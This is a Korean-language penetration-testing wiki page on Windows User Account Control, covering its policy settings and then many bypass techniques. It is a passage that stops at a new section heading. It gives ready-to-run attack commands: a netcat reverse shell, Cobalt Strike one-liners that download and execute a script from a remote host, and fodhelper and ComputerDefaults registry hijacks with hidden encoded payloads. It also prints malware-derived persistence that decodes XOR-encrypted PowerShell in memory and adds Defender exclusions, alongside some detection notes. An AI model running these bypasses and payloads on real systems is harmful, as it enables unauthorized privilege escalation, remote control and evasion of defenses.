# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - 사용자 계정 컨트롤

{{#include ../../banners/hacktricks-training.md}}

## UAC

[사용자 계정 컨트롤(UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)은 **권한 상승 작업에 대한 동의 확인 창**을 표시하는 기능입니다. 애플리케이션마다 `integrity` 수준이 다르며, **높은 수준**의 프로그램은 **시스템을 손상시킬 가능성이 있는** 작업을 수행할 수 있습니다. UAC가 활성화되면 관리자가 이러한 애플리케이션/작업에 시스템에 대한 관리자 수준 액세스 권한을 부여해 실행하도록 명시적으로 승인하지 않는 한, 애플리케이션과 작업은 항상 **관리자 권한이 없는 계정의 보안 컨텍스트에서 실행됩니다** . 이는 의도하지 않은 변경으로부터 관리자를 보호하는 편의 기능이며, 보안 경계로 간주되지는 않습니다.<sup>[[2]](#references)</sup>

무결성 수준에 대한 자세한 내용:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

UAC가 적용되면 관리자 사용자에게 토큰 두 개가 제공됩니다. 일반 작업을 중간 무결성 수준에서 수행하기 위한 표준 사용자 토큰과 관리자 권한이 있는 토큰입니다.

[이 페이지](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)에서는 로그온 프로세스와 사용자 환경을 포함해 UAC의 작동 방식과 UAC 아키텍처를 자세히 설명합니다.<sup>[[2]](#references)</sup> 관리자는 보안 정책을 사용해 조직에 맞게 로컬 수준(secpol.msc 사용)에서 UAC 작동 방식을 구성할 수 있으며, Active Directory 도메인 환경에서는 그룹 정책 개체(GPO)를 통해 구성하고 배포할 수도 있습니다. 다양한 설정에 대한 자세한 내용은 [여기](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings)에서 확인할 수 있습니다. UAC에 설정할 수 있는 그룹 정책 설정은 10가지입니다. 다음 표에서 자세한 내용을 확인할 수 있습니다.

| 그룹 정책 설정                                                                                                                                                                                                                                                                                                                                                           | 레지스트리 키                | 기본 설정                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [사용자 계정 컨트롤: 기본 제공 관리자 계정에 대한 관리자 승인 모드](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (사용 안 함)                                             |
| [사용자 계정 컨트롤: 관리자 승인 모드에서 관리자의 권한 상승 확인 창 동작](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5`(보안 데스크톱에서 Windows 이외의 바이너리에 대한 동의 확인) |
| [사용자 계정 컨트롤: 표준 사용자의 권한 상승 확인 창 동작](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1`(보안 데스크톱에서 자격 증명 입력 요청)         |
| [사용자 계정 컨트롤: 애플리케이션 설치를 감지하고 권한 상승 요청](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1`(사용—Enterprise에서는 기본적으로 사용 안 함)           |
| [사용자 계정 컨트롤: 서명되고 유효성이 확인된 실행 파일만 권한 상승 허용](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (사용 안 함)                                             |
| [사용자 계정 컨트롤: 보안 위치에 설치된 UIAccess 애플리케이션만 권한 상승 허용](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (사용)                                              |
| [사용자 계정 컨트롤: 모든 관리자를 관리자 승인 모드로 실행](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (사용)                                              |
| [사용자 계정 컨트롤: UIAccess 애플리케이션이 보안 데스크톱을 사용하지 않고 권한 상승을 요청하도록 허용](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (사용 안 함)                                             |
| [사용자 계정 컨트롤: 권한 상승을 요청할 때 보안 데스크톱으로 전환](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (사용)                                              |
| [사용자 계정 컨트롤: 파일 및 레지스트리 쓰기 실패를 사용자별 위치로 가상화](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (사용)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Windows 소프트웨어 설치 정책

**로컬 보안 정책** (대부분의 시스템에서 "secpol.msc")은 기본적으로 **관리자가 아닌 사용자가 소프트웨어를 설치하지 못하도록** 구성되어 있습니다. 즉, 관리자가 아닌 사용자가 소프트웨어 설치 프로그램을 다운로드할 수 있더라도 관리자 계정 없이는 실행할 수 없습니다.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>UAC에서 권한 상승을 요청하도록 설정하는 레지스트리 키

관리자 권한이 없는 일반 사용자로서, "일반" 계정이 특정 작업을 수행하려고 할 때 **UAC에서 자격 증명을 요청하도록** 설정할 수 있습니다. 이렇게 하려면 특정 **레지스트리 키**를 수정해야 하며, 관리자 권한이 필요합니다. 단, **UAC 우회**가 있거나 공격자가 이미 관리자로 로그인한 경우는 예외입니다.

사용자가 **Administrators** 그룹에 속해 있더라도, 이러한 변경을 적용하면 관리 작업을 수행할 때 **계정 자격 증명을 다시 입력**해야 합니다.

**실제로는 이미 권한 상승 토큰을 확보했거나, UAC를 우회할 수 있거나, 이러한 키를 변경할 수 있는 잘못된 구성이 있는 경우에만 유용합니다. 그렇지 않으면 레지스트리 쓰기 자체가 차단됩니다.**

변경해야 하는 레지스트리 키와 항목은 다음과 같습니다(괄호 안은 기본값).

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

로컬 보안 정책 도구를 통해 수동으로 변경할 수도 있습니다. 변경한 뒤에는 관리 작업을 수행할 때 사용자에게 자격 증명을 다시 입력하라는 메시지가 표시됩니다.

### <span class="translation-source-anchor" id="note"></span>참고

**사용자 계정 컨트롤은 보안 경계가 아닙니다.** 따라서 일반 사용자는 로컬 권한 상승 취약점을 악용하지 않고는 자신의 계정에서 벗어나 관리자 권한을 얻을 수 없습니다.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>사용자에게 '컴퓨터 전체 액세스' 요청

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>UAC 권한

- Internet Explorer 보호 모드는 무결성 검사를 사용해 높은 무결성 수준의 프로세스(예: 웹 브라우저)가 낮은 무결성 수준의 데이터(예: 임시 인터넷 파일 폴더)에 접근하지 못하도록 합니다. 이는 브라우저를 낮은 무결성 토큰으로 실행하여 구현됩니다. 브라우저가 낮은 무결성 영역에 저장된 데이터에 접근하려고 하면 운영 체제가 프로세스의 무결성 수준을 확인하고 그에 따라 접근을 허용합니다. 이 기능은 원격 코드 실행 공격이 시스템의 민감한 데이터에 접근하지 못하도록 방지하는 데 도움이 됩니다.
- 사용자가 Windows에 로그인하면 시스템은 사용자의 권한 목록이 포함된 액세스 토큰을 만듭니다. 권한은 사용자의 권리와 기능을 조합한 것으로 정의됩니다. 토큰에는 사용자의 자격 증명 목록도 포함됩니다. 이 자격 증명은 컴퓨터와 네트워크 리소스에서 사용자를 인증하는 데 사용됩니다.

### <span class="translation-source-anchor" id="autoadminlogon"></span>자동 관리자 로그인

시작 시 특정 사용자로 Windows에 자동 로그인하도록 구성하려면 **`AutoAdminLogon` 레지스트리 키**를 설정합니다. 키오스크 환경이나 테스트 목적으로 유용합니다. 레지스트리에 암호가 노출되므로 보안이 유지되는 시스템에서만 사용하세요.

레지스트리 편집기 또는 `reg add`를 사용하여 다음 키를 설정합니다:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = 사용자 이름
  - `DefaultPassword` = 암호

일반 로그인 동작으로 되돌리려면 `AutoAdminLogon`을 0으로 설정합니다.

## <span class="translation-source-anchor" id="uac-bypass"></span>UAC 우회

> [!TIP]
> 피해자에게 그래픽으로 접근할 수 있다면 UAC 프롬프트가 표시될 때 "예"를 클릭하기만 하면 되므로 UAC 우회는 간단합니다.

다음 상황에서는 UAC 우회가 필요합니다. **UAC가 활성화되어 있고, 프로세스가 중간 무결성 컨텍스트에서 실행 중이며, 사용자 계정이 관리자 그룹에 속해 있어야 합니다**.

UAC가 다른 수준(기본값)이 아니라 가장 높은 보안 수준(항상)으로 설정된 경우 UAC를 우회하기가 **훨씬 더 어렵다는 점을 언급하는 것이 중요합니다.**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>중간 무결성 셸에서 빠르게 초기 점검하기

우회를 시도하기 전에 현재 상황이 적합한지 확인하고 호스트 빌드를 이미 알려진 작동 방법과 대조하세요:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

실무 참고 사항:
- `EnableLUA=0`이면 우회가 필요하지 않습니다. 관리자 토큰은 무엇이든 높은 무결성을 직접 요청할 수 있습니다.
- `ConsentPromptBehaviorAdmin=2` 또는 `5`는 자동 상승 또는 COM 기반 우회에서 흔히 나타나는 구성입니다.
- `Always Notify`은 기준을 높이지만, 실패를 단정하지 말고 정확한 빌드에서 테스트해야 합니다. UACME는 최신 Windows 빌드에서도 `AlwaysNotify compatible` 일부 방법을 계속 추적합니다.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC 비활성화됨

UAC가 이미 비활성화되어 있다면(`ConsentPromptBehaviorAdmin`이 **`0`** 인 경우), 다음과 같은 방법으로 **관리자 권한의 리버스 셸을 실행**할 수 있습니다(높은 무결성 수준).

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>토큰 복제를 이용한 UAC 우회

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>로컬 RPC + 재사용 가능한 디버그 개체

AppInfo 로컬 RPC 인터페이스 `201ef99a-7fa0-444c-9399-19ba84f12a1a`는 디버깅이 활성화된 프로세스를 만들 수 있습니다. 동일한 스레드에서 디버그 생성된 프로세스들은 해당 스레드의 디버그 개체를 공유합니다. 생성 디버그 이벤트에는 RPC 결과 자체가 제한된 액세스 권한만 부여하더라도 모든 권한을 가진 프로세스 핸들이 포함됩니다. 이를 통해 디버그 개체 재사용은 Administrators 그룹의 중간 무결성 수준 사용자에게 UAC 권한 상승 기법이 됩니다.<sup>[[11]](#references)[[12]](#references)</sup>

실용적인 공격 흐름은 다음과 같습니다.<sup>[[11]](#references)[[12]](#references)</sup>

1. 로컬 RPC 메서드를 직접 또는 `NdrAsyncClientCall`을 통해 호출해, 디버깅이 활성화된 비상승 희생 프로세스를 만듭니다.
2. `ProcessDebugObjectHandle`을 `NtQueryInformationProcess`로 조회하고, `NtRemoveProcessDebug`로 분리한 뒤 개체를 보관하고 희생 프로세스를 종료합니다.
3. 동일한 RPC 인터페이스를 사용해 신뢰되는 자동 상승 프로세스를 만든 다음, `DbgUiSetThreadDebugObject`를 통해 저장해 둔 개체를 호출 스레드에 연결합니다.
4. `WaitForDebugEvent`를 호출하고 `CREATE_PROCESS_DEBUG_EVENT` 프로세스 핸들을 가져온 뒤, 계속 진행하기 전에 `NtDuplicateObject`로 복제합니다.
5. 복제한 핸들을 `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)`에 제공하고 확장된 시작 정보 구조체를 사용해 페이로드를 실행합니다. 이렇게 하면 상승된 프로세스 컨텍스트를 재사용하는 동시에 자식 프로세스가 신뢰할 만한 부모 관계를 가진 것처럼 보이게 됩니다.

자동 상승 바이너리만이 아니라 다음과 같은 짧은 연쇄를 찾아보세요. 로컬 AppInfo RPC를 통한 프로세스 생성, `ProcessDebugObjectHandle` 조회, 디버거 분리/재연결, 즉각적인 생성 디버그 이벤트, 핸들 복제, 그리고 기록된 부모 프로세스가 생성 API를 수행한 프로세스와 일치하지 않는 자식 프로세스입니다.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**매우** 기본적인 UAC "우회"(전체 파일 시스템 액세스)

Administrators 그룹에 속한 사용자 셸을 가지고 있다면 SMB(파일 시스템)를 통해 **C$ 공유를 탑재**하여 새 드라이브로 로컬에 연결할 수 있으며, 그러면 **파일 시스템의 모든 항목에 액세스**할 수 있습니다(Administrator 홈 폴더까지도).

> [!WARNING]
> **이 방법은 더 이상 작동하지 않는 것 같습니다**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Cobalt Strike를 이용한 UAC 우회

Cobalt Strike 기법은 UAC가 최고 보안 수준으로 설정되어 있지 않은 경우에만 작동합니다.

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire**와 **Metasploit**에도 **UAC**를 **우회**하는 여러 모듈이 있습니다.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>상승된 COM 인터페이스(`ICMLuaUtil` / `CMSTPLUA`)

최신 빌드에서도 자동 상승 COM 개체는 여전히 실용적인 UAC 공격 표면입니다. `ICMLuaUtil`은 현재 Windows 계열에서도 작동하는 것으로 UACME에 계속 기록되어 있으며, 공격 도구는 대화형 데스크톱 프로세스와 `CMSTPLUA`를 결합하는 방식으로 계속 진화하고 있습니다, 64비트 실행, 때로는 COM Elevation Moniker를 호출하기 전에 PEB/프로세스를 가장하는 방식까지 결합해<sup>[[3]](#references)</sup>

실용적인 팁:
- 사용자의 **대화형 세션** (일반적으로 `explorer.exe` 또는 그 하위 프로세스)에서 **64비트** 프로세스를 우선 사용하세요.
- 일반 셸이 실패하면 단순한 `CreateProcess` 래퍼 대신 BOF/UACME 구현에서 다시 시도하세요.
- 자식 프로세스는 **별도의 권한 상승 프로세스**에서 실행될 것으로 예상하세요. 많은 BOF는 현재 비콘 자체의 권한을 즉시 상승시키지 않습니다.

### <span class="translation-source-anchor" id="krbuacbypass"></span>KRBUAC 우회

문서 및 도구: [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>UAC 우회 악용 기법

[**UACME**](https://github.com/hfiref0x/UACME)는 UAC 우회 기법 모음입니다. Visual Studio 또는 MSBuild로 컴파일하세요. 빌드하면 여러 실행 파일(예: `Source\Akagi\output\x64\Debug\Akagi.exe`)이 생성되므로, 대상 빌드에 적합한 방법을 선택하세요.<sup>[[3]](#references)</sup>\
주의하세요. 일부 우회 기법은 사용자에게 경고가 될 수 있는 프로그램이나 프롬프트를 표시합니다.<sup>[[3]](#references)</sup>

UACME에는 **각 기법이 작동하기 시작한 빌드 버전**이 표시되어 있습니다.<sup>[[3]](#references)</sup> 사용 중인 버전에 영향을 미치는 기법을 검색할 수 있습니다:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

또한 [이](https://en.wikipedia.org/wiki/Windows_10_version_history) 페이지를 사용하면 빌드 버전에서 Windows 릴리스 `1607`을 확인할 수 있습니다.

실용적인 작업 흐름은 먼저 **호스트 빌드의 적합성을 평가한 다음**, 일치하는 방법을 실행하는 것입니다:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage`는 로컬 빌드를 알려진 UAC 기법과 빠르게 비교하므로, 작동하지 않는 PoC를 신속히 걸러내는 데 유용합니다.<sup>[[4]](#references)</sup>
- `UACME`는 우회 기법을 정확한 빌드에 대응시키는 데 여전히 가장 좋은 공개 카탈로그입니다. 버전 3.7.1에는 기법 83~85가 추가되었으며, 이전 릴리스에서는 기존 기법을 **Windows 11 25H2**에서 재테스트했습니다. 예전 PoC가 그대로 적용된다고 가정하지 말고 기법 표와 릴리스 노트를 다시 확인하세요.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Always Notify에서도 작동하는 WNF/UIAccess 체인(UACME 3.7.1)

`Always Notify`가 모든 UAC 우회를 막는 것은 아닙니다. UACME 3.7.1에는 사용자가 제어하는 환경/프로토콜 상태와 권한 상승된 예약 작업 또는 UIAccess 동작을 결합하는 새로운 x64 기법 세 가지가 구현되어 있으며, 모두 `AlwaysNotify compatible`로 표시되어 있습니다:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** `SystemRoot`를 리디렉션하여 WNF가 트리거하는 `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask`로 권한 상승된 `taskhostw.exe`가 `unifiedconsent.dll`을 사이드로드하도록 합니다. UACME는 Windows 10 빌드 19041부터 이 기법을 추적합니다.
- **84 — TabTip:** 동일한 환경 변수 원시 기능을 UIAccess `TabTip.exe`에 적용합니다. 빌드에 따라 `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` 또는 `rsaenh.dll`을 로드하며, 이후 생성된 높은 무결성 수준의 UIAccess 컨텍스트에서 다음 단계로 진행합니다. UACME는 Windows 8.1/Server 2016부터 이 기법을 추적합니다.
- **85 — Narrator:** 사용자별 `feedback-hub` 프로토콜을 가로채고 `Alt+CapsLock+F`로 Narrator를 조작한 다음, `OskSupport.dll`을 사이드로드하는 쓰기 가능한 `osk.exe` 복사본을 실행합니다. 이 기법에는 대화형 데스크톱이 필요하며 Windows 10 1809/Server 2019부터 추적됩니다.

UACME 문서에 따라 페이로드 유닛과 Akagi를 빌드한 후, 해당 기법 번호를 실행하세요(선택적 명령의 기본값은 `cmd.exe`입니다):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

기법 84와 85는 UIAccess 및 데스크톱 상호 작용에 의존하므로, 세션 0 또는 비대화형 서비스 셸에서 그대로 작동할 것으로 기대하지 마세요. 세 기법 모두 환경/프로토콜 상태를 조작하고 DLL을 배치하므로, 테스트 후 구현을 점검하고 해당 아티팩트를 제거하세요.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Quick Assist WebView2 로더 재정의(항상 알림)

클래식 UAC에서는 서명된 UIAccess `QuickAssist.exe`가 **항상 알림**으로 설정되어 있어도 동의 프롬프트 없이 시작할 수 있습니다. 이 프로그램의 WebView2 로더는 사용자별 `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` 재정의를 허용하며, 문자열 값 `QuickAssist.exe`가 선택한 폴더를 가리키도록 설정합니다. 해당 폴더에 `EBWebView\x64\EmbeddedBrowserWebView.dll`(또는 32비트 빌드에서는 `x86`)에 공격자 DLL이 있으면, 해당 DLL은 높은 무결성 수준의 UIAccess 프로세스 안에서 로드됩니다. 이는 **아직 관리자 토큰이 아닙니다**. 관리자 권한을 얻으려면 같은 데스크톱에 창이 있는 기존의 높은 무결성 수준 프로세스로 전환하거나, 해당 프로세스를 만드는 액세스 가능한 상승된 작업을 시작한 다음, [UIAccess 창 후크/프로세스 핸들 워크플로](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape)를 사용합니다.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

원래 PoC는 WebView2 DLL과 버전 리소스를 패키징하고, 임시 재정의를 기록한 뒤 `ms-quick-assist:`를 시작하고, 이후 관련 파일을 제거합니다. PoC와 샘플 DLL을 빌드한 다음 Quick Assist와 WebView2가 설치된 대화형 클라이언트 세션에서 테스트하세요. UACME의 **81**번 메서드도 또 다른 구현입니다. 현재 **관리자 보호** 빌드에서도 작동한다고 가정하지 마세요. Microsoft는 UIAccess 실행 시 필터링된 섀도 관리자 토큰을 사용하도록 변경하여, 이 로더 재정의의 전제 조건인 공유 사용자 프로필을 제거했습니다.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UAC 우회 – fodhelper.exe (레지스트리 하이재킹)

신뢰할 수 있는 바이너리 `fodhelper.exe`는 최신 Windows에서 자동으로 권한 상승됩니다. 실행되면 아래의 사용자별 레지스트리 경로를 조회하면서 `DelegateExecute` 동사를 검증하지 않습니다. 해당 위치에 명령을 심으면 중간 무결성 프로세스(사용자가 Administrators 그룹에 속함)가 UAC 프롬프트 없이 높은 무결성 프로세스를 생성할 수 있습니다.

fodhelper가 조회하는 레지스트리 경로:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShell 단계(페이로드를 설정한 다음 트리거)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- 현재 사용자가 Administrators 그룹의 구성원이고 UAC 수준이 기본값/관대한 설정(추가 제한이 있는 항상 알림이 아님)일 때 작동합니다.
- 64비트 Windows에서 32비트 프로세스로부터 64비트 PowerShell을 시작하려면 `sysnative` 경로를 사용하세요.
- 페이로드는 어떤 명령이든 사용할 수 있습니다(PowerShell, cmd 또는 EXE 경로). 은밀성을 위해 사용자 입력을 요구하는 UI는 피하세요.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>같은 `ms-settings` 처리기를 트리거하는 `ComputerDefaults.exe`

`ComputerDefaults.exe`는 `fodhelper.exe`와 동일한 사용자별 `ms-settings\Shell\Open\command` 연결을 확인합니다.<sup>[[13]](#references)[[14]](#references)</sup> 위에서 기본 명령과 빈 `DelegateExecute` 값을 설정한 후, 대체 트리거로 `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"`를 사용하세요. 레지스트리 설정을 반복하지 마세요.<sup>[[13]](#references)[[14]](#references)</sup> 위의 `fodhelper.exe` 설명에 나온 중간 무결성 관리자 및 UAC 정책 관련 전제 조건은 여전히 적용됩니다.<sup>[[2]](#references)[[3]](#references)</sup> UACME는 Windows 10 RS4(빌드 17134)부터 이 트리거를 목록에 포함하므로 대상 빌드에서 확인하세요.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>CurVer/확장명 하이재킹 변형(HKCU만 사용)

`fodhelper.exe`를 악용하는 최근 샘플은 `DelegateExecute`를 피하고, 대신 사용자별 `CurVer` 값을 통해 **`ms-settings` ProgID를 리디렉션**합니다. 자동 권한 상승 바이너리는 여전히 `HKCU` 아래에서 처리기를 확인하므로 키를 심는 데 관리자 토큰이 필요하지 않습니다:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

권한이 상승되면 악성코드는 일반적으로 **향후 프롬프트를 비활성화**하기 위해 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin`를 `0`으로 설정한 다음 추가적인 방어 회피를 수행합니다(예: `Add-MpPreference -ExclusionPath C:\ProgramData`). 그런 다음 높은 무결성으로 실행되도록 지속성을 다시 설정합니다. 일반적인 지속성 작업은 **XOR로 암호화된 PowerShell 스크립트**을 디스크에 저장하고 매시간 메모리에서 디코딩해 실행합니다:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

이 변형 역시 드로퍼를 정리하고 스테이징된 페이로드만 남깁니다. 따라서 탐지는 **`CurVer` 하이재킹**, `ConsentPromptBehaviorAdmin` 변조, Defender 제외 항목 생성 또는 메모리에서 PowerShell을 복호화하는 예약 작업의 모니터링에 의존합니다.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>`HKCU\Environment\windir`를 이용한 `SilentCleanup` 작업 기반 UAC 우회

